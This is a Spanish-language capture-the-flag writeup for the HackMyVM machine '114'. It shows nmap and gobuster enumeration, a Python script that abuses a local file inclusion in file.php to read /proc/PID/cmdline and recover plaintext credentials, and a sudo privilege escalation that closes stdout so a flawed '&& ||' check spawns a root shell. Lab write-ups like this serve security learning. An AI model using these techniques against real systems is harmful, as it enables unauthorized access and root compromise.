---
tags:
  - HackMyVm
  - Writeup
tipo: writeup
plataforma: HackMyVm
creador: LingMj
dificultad: Fácil
so: Linux
estado: Completada
---
---
## Hosts discovery (descubrimiento de hosts)
```bash
❯ nmap -sn 192.168.0.0/24 | grep "Nmap scan"          
Nmap scan report for 192.168.0.1
Nmap scan report for 114 (192.168.0.122)
Nmap scan report for navi (192.168.0.131)
```

---
## Enumeración
```bash
# Nmap 7.99 scan initiated Tue May 19 05:05:12 2026 as: /usr/lib/nmap/nmap -p 22,80 -sCV -sS -Pn -vvv -oN nmap.txt -oX nmap.xml 192.168.0.122
Nmap scan report for 114 (192.168.0.122)
Host is up, received arp-response (0.00038s latency).
Scanned at 2026-05-19 05:05:12 -04 for 7s

PORT   STATE SERVICE REASON         VERSION
22/tcp open  ssh     syn-ack ttl 64 OpenSSH 8.4p1 Debian 5+deb11u3 (protocol 2.0)
| ssh-hostkey: 
|   3072 f6:a3:b6:78:c4:62:af:44:bb:1a:a0:0c:08:6b:98:f7 (RSA)
| ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQDRmicDuAIhDTuUUa37WCIEK2z2F1aDUtiJpok20zMzkbe1B41ZvvydX3JHjf7mgl0F/HRQlGHiA23Il+dwr0YbbBa2ggd5gDl95RSHhuUff/DIC10OFbP3YU8A4ItFb8pR6dN8jr+zU1SZvfx6FWApSkTJmeLPq9PN889+ibvckJcOMqrm1Y05FW2VCWn8QRvwivnuW7iU51IVz7arFe8JShXOLu0ANNqZEXyJyWjaK+MqyOK6ZtoWdyinEQFua81+tBZuvS+qb+AG15/h5hBsS/tUgVk5SieY6cCRvkYFHB099e1ggrigfnN4Kq2GvzRUYkegjkPzJFQ7BhPyxT/kDKrlVcLX54sXrp0poU5R9SqSnnESXVM4HQfjIIjTrJFufc2nBF+4f8dH3qtQ+jJkcPEKNVSKKEDULEk1BSBdokhh1GidxQY7ok+hEb9/wPmo6RBeb1d5t11SP8R5UHyI/yucRpS2M8hpBaovJv8pX1VwpOz3tUDJWCpkB3K8HDk=
|   256 bb:e8:a2:31:d4:05:a9:c9:31:ff:62:f6:32:84:21:9d (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBI2Hl4ZEYgnoDQflo03hI6346mXex6OPxHEjxDufHbkQZVosDPFwZttA8gloBLYLtvDVo9LZZwtv7F/EIiQoIHE=
|   256 3b:ae:34:64:4f:a5:75:b9:4a:b9:81:f9:89:76:99:eb (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILRLvZKpSJkETalR4sqzJOh8a4ivZ8wGt1HfdV3OMNY1
80/tcp open  http    syn-ack ttl 64 Apache httpd 2.4.62 ((Debian))
|_http-server-header: Apache/2.4.62 (Debian)
|_http-title: 400 Bad Request
MAC Address: 08:00:27:57:17:88 (Oracle VirtualBox virtual NIC)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Tue May 19 05:05:19 2026 -- 1 IP address (1 host up) scanned in 6.86 seconds

```

| Vector | Servicio (Puerto) | Versión             | Qué permite                          | Qué intentar        | Notas |
| ------ | ----------------- | ------------------- | ------------------------------------ | ------------------- | ----- |
| 1      | ssh (22)          | OpenSSH 8.4p1       | Acceso autentificado a la maquina    | Buscar credenciales |       |
| 2      | http (80)         | Apache httpd 2.4.62 | Gran abanico de vulnerabilidades web |                     |       |

### http 
Al acceder a la web alojada en el puerto 80 podemos ver lo siguiente
![[Pasted image 20260519101649.png]]
El mensaje en chino dice lo siguiente `Cuanta más gente conozco, más me encantan los perros

Al hacer un descubrimiento de archivo y directorios con gobuster me topo con los siguiente archivos:
```
index.html     [Status: 200, Size: 615, Words: 177, Lines: 27, Duration: 1ms]
file.php       [Status: 500, Size: 0, Words: 1, Lines: 1, Duration: 5ms]
```
Tenemos un archivo `file.php` con un código de estado **500**. Este error indica que el servidor encontró una condición inesperada al momento de intentar procesar el archivo PHP que le impide completar la solicitud, pero en si el archivo existe

Luego de probar un par de cosas mas decido fuzzear parametro en el archivo `file.php`. Fue de esta forma como se pudo determinar un parametro `file` el cual nos permite leer archivos internos del sistema
```
file           [Status: 200, Size: 1394, Words: 13, Lines: 27, Duration: 15ms]
```

---
## Explotación
Después de probar muchas cosas recurrí al video de [Miguel A.](https://www.youtube.com/watch?v=V7uWnP88kw4&t=205s) en YouTube resolviendo la maquina, fue así como descubrir que se puede enumerar los procesos del sistema usando `/proc/[PID]/cmdline` y que esa era la ruta a seguir, por lo que construí un script en python para poder enumerar los proceso
```python
#!/usr/bin/python3
import requests

for i in range(0, 10000):
    url = f"http://192.168.0.122/file.php?file=/proc/{i}/cmdline"
    peticion = requests.get(url)
    if len(peticion.text) > 0:
        print(f"[+] PID {i} is valid")
        print(f"[+] Command line: {peticion.text}")
```

Es de esta forma como podemos ver esto
```bash
[+] PID 333 is valid
[+] Command line: service --user welcome --password 6WXqj9Vc2tdXQ3TN0z54 --host localhost --port 8080infinity
```

Ya con credenciales podemos acceder a la maquina a travez de ssh 
```
welcome@114:~$ whoami ; hostname ; hostname -I
welcome
114
192.168.0.122 
```

---
## Post Explotación
Al usar el comando `sudo -l` podemos ver que tenemos permisos para ejecutar los siguiente scripts como root
```
(ALL) NOPASSWD: /opt/read.sh
(ALL) NOPASSWD: /opt/short.sh
```

El archivo critico aqui es `/opt/short.sh`, al leerlo vemos lo siguiente:
```bash
#!/bin/bash

PATH=/usr/bin
My_guess=$RANDOM

echo "This is script logic"
cat << EOF
if [ "$1" != "$My_guess" ] ;then
    echo "Nop"; 
else
    bash -i;
fi
EOF

[ "$1" != "$My_guess" ] && echo "Nop" || bash -i
```
Este script intenta ser un juego donde debes adivinar un número aleatorio (`$My_guess`) para obtener una shell (`bash -i`).

El script se vuelve **crítico** por un fallo de lógica al encadenar los operadores `&&` y `||`. En Bash, la estructura `A && B || C` no es un `if/else` real. Si el comando `B` (`echo "Nop"`) falla por cualquier motivo, el intérprete ejecutará automáticamente `C` (`bash -i`), **sin importar si la adivinanza (`A`) fue correcta o no**.

---
## Escalada de privilegios
Este script se puede explotar cerrando el comando `echo` usando `>&-` como parametro, esta secuencia lo que hace es cerrar el descriptor de archivos pasando así a la ejecución del comando `bash -i`
```bash
welcome@114:~$ sudo /opt/short.sh >&-
```

Ya con eso tenemos la sesión como root, pero ahora al escribir un comando da error, para solucionarlo hay que ejecutar lo siguiente `exec 1>&0 2>&0`
```
root@114:/home/welcome# id
id: write error: Bad file descriptor
root@114:/home/welcome# exec 1>&0 2>&0
root@114:/home/welcome# id
uid=0(root) gid=0(root) groups=0(root)
```

